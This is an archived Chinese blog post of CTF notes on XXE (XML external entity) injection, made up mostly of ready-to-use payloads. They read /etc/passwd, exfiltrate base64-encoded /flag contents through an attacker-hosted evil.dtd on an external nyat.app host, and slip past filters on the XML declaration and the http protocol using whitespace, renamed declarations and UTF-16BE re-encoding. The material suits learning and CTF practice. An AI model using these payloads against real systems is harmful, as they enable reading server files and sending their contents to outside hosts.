---
title: XXE积累
author: 伊卡洛维奇
blog_name: Ikalovic@Hexo
blog_url: https://lunereal.1kal0vic.top/
source_url: https://lunereal.1kal0vic.top/2025/07/04/xxe
published_at: '2025-07-04'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- -web
summary: 外部注入直接读取文件payload1 12345<!DOCTYPE xxe [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><creds> <ctfshow>&xxe;</ctfshow></creds>
  读取如何外带在网页下设置evil.dtd,代码
license: 版权归原作者所有
content_hash: sha256:8ba85edc1b06f1915f0c6996460c6acf53af96821a12df36e5544f7e5acba5b5
---

> **原文标题**：XXE积累
> **作者 / 博客**：伊卡洛维奇（[Ikalovic@Hexo](https://lunereal.1kal0vic.top/)）
> **原文链接**：<https://lunereal.1kal0vic.top/2025/07/04/xxe>
> **发布日期**：2025-07-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 外部注入

## 直接读取文件

payload1

```
<!DOCTYPE xxe [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<creds>
    <ctfshow>&xxe;</ctfshow>
</creds>
```

## 读取如何外带

在网页下设置evil.dtd,代码如下:

```
<!ENTITY % all
    "<!ENTITY &#x25; send SYSTEM 'https://www-map.u28161.nyat.app:47469/xxe/1.php?data=%data;'>"
>
%all;
```

在bp里传输数据如下：

```
<?xml version="1.0" encoding="UTF-8" ?>
<!DOCTYPE root [
        <!ELEMENT root ANY >
        <!ENTITY % data SYSTEM "php://filter/read=convert.base64-encode/resource=/flag">
        <!ENTITY % dtd SYSTEM "https://www-map.u28161.nyat.app:47469/xxe/evil.dtd">
        %dtd;
        %send;
        ]>
<root></root>
```

## 被禁用后常见的绕过

### 一.滤了 <?xml version=”1.0”

#### 1.不写XML声明绕过

payload:

evil.dtd同上，bp传递数据如下:

```
<!DOCTYPE root [
        <!ELEMENT root ANY >
        <!ENTITY % data SYSTEM "php://filter/read=convert.base64-encode/resource=/flag">
        <!ENTITY % dtd SYSTEM "https://www-map.u28161.nyat.app:47469/xxe/evil.dtd">
        %dtd;
        %send;
        ]>
<root></root>
```

#### 2.在xml后面多加个空格绕过

bp里数据如下：

```
<?xml   version="1.0" encoding="UTF-8" ?>
<!DOCTYPE root [
        <!ELEMENT root ANY >
        <!ENTITY % data SYSTEM "php://filter/read=convert.base64-encode/resource=/flag">
        <!ENTITY % dtd SYSTEM "https://www-map.u28161.nyat.app:47469/xxe/evil.dtd">
        %dtd;
        %send;
        ]>
<root></root>
```

#### 3.把xml改成其他你喜欢的东西

```
<?fuck   version="1.0" encoding="UTF-8" ?>
<!DOCTYPE root [
        <!ELEMENT root ANY >
        <!ENTITY % data SYSTEM "php://filter/read=convert.base64-encode/resource=/flag">
        <!ENTITY % dtd SYSTEM "https://www-map.u28161.nyat.app:47469/xxe/evil.dtd">
        %dtd;
        %send;
        ]>
<root></root>
```

### 二. 过滤了http协议

#### 1.使用 UTF-16 编码绕过

payload.xml文件内容:

```
<!DOCTYPE root [
        <!ELEMENT root ANY >
        <!ENTITY % data SYSTEM "php://filter/read=convert.base64-encode/resource=/flag">
        <!ENTITY % dtd SYSTEM "https://www-map.u28161.nyat.app:47469/xxe/evil.dtd">
        %dtd;
        %send;
        ]>
<root></root>
```

第一步，在linux坏境下使用指令cat payload.xml | iconv -f utf-8 -t utf-16be > payload.8-16be.xml。

第二步，在burp里面输入文件标识`<?fuck version="1.0" encoding="UTF-16BE" ?>`

第三步，bp，在请求框里右键，点击从文件粘贴（注意，必须从文件粘贴，不能直接复制粘贴，不然格式会乱从而无法识别）

第四步，发送请求，成功（
